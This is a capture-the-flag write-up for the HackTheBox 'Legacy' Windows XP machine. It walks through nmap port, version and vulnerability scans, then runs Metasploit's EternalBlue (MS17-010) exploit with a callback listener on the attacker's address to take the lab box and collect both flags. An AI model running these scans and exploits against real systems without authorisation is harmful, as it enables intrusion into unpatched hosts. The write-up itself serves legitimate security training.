---
description: >-
  Legacy HackTheBox Easy Windows machine writeup covering SMB Enumeration, Eternalblue
  Exploitation (MS17-010) (Triple Z Exploit), with practical enumeration, exploitation,
  foothold, and privilege escalation notes.
icon: windows
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - legacy
  - smb-enumeration
  - penetration-testing
  - privilege-escalation
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
---

# Legacy HackTheBox Writeup

{% embed url="https://app.hackthebox.com/machines/Legacy" %}

{% hint style="warning" %}
**Skills:**

* SMB Enumeration
* Eternalblue Exploitation (MS17-010) (Triple Z Exploit)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2814).png" alt=""><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/{C7AD8C76-D8C3-4F1F-AAEF-0474008C8C4C}.png" alt=""><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.10.10.4 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{5F8482C0-7066-44AA-83BF-D49B0FEDE417}.png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Using the extractPorts function to in a concise format display open ports and copy them into the clipboard (135,139,445)

<figure><img src="../../../.gitbook/assets/{BD1E2AE5-B04D-4C5E-BC20-8C6FDDD104D2}.png" alt="" width="563"><figcaption></figcaption></figure>

Port Version Scan with Nmap:

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p135,139,445 10.10.10.4 -oN targeted
```

<figure><img src="../../../.gitbook/assets/{031F43E8-FAFD-4C91-B986-A335F8C8C367}.png" alt=""><figcaption></figcaption></figure>

## Eternalblue Exploitation - SMB (MS17-010)

Nmap analysis tells us that the target server runs a version of Windows XP, allowing us to try to exploit the MS17-010 vulnerability.

We launch an Nmap scan to check the presence of this vulnerability:

```bash
nmap --script "vuln and safe" -p445 10.10.10.4 -oN smbScan
```

This scan confirms that the machine is vulnerable to MS17-010.

<figure><img src="../../../.gitbook/assets/{95C9F748-3BDD-4108-A0C9-342FEA968B50}.png" alt=""><figcaption></figcaption></figure>

### **Exploitation with Metasploit**

We're looking for the feat in Metasploit:

```
msfconsole 
search eternalblue 
```

We select the first exploit listed:

```
use 1
```

<figure><img src="../../../.gitbook/assets/image (2815).png" alt=""><figcaption></figcaption></figure>

We configure the options:

```bash
set RHOSTS 10.10.10.4
set LHOST 10.10.14.50
set LPORT 443
```

<figure><img src="../../../.gitbook/assets/{F4CDB417-177D-4855-914B-48AF67C13A20}.png" alt="" width="563"><figcaption></figcaption></figure>

Then we launch the feat:

<figure><img src="../../../.gitbook/assets/{682A1B28-A6D8-40E0-9CC3-C3ABB75BE752}.png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2816).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/{35B688E4-5129-4A78-9119-421B07F014A8}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{06533222-3DFF-4AA6-AD44-F458E9BE2102}.png" alt="" width="514"><figcaption></figcaption></figure>
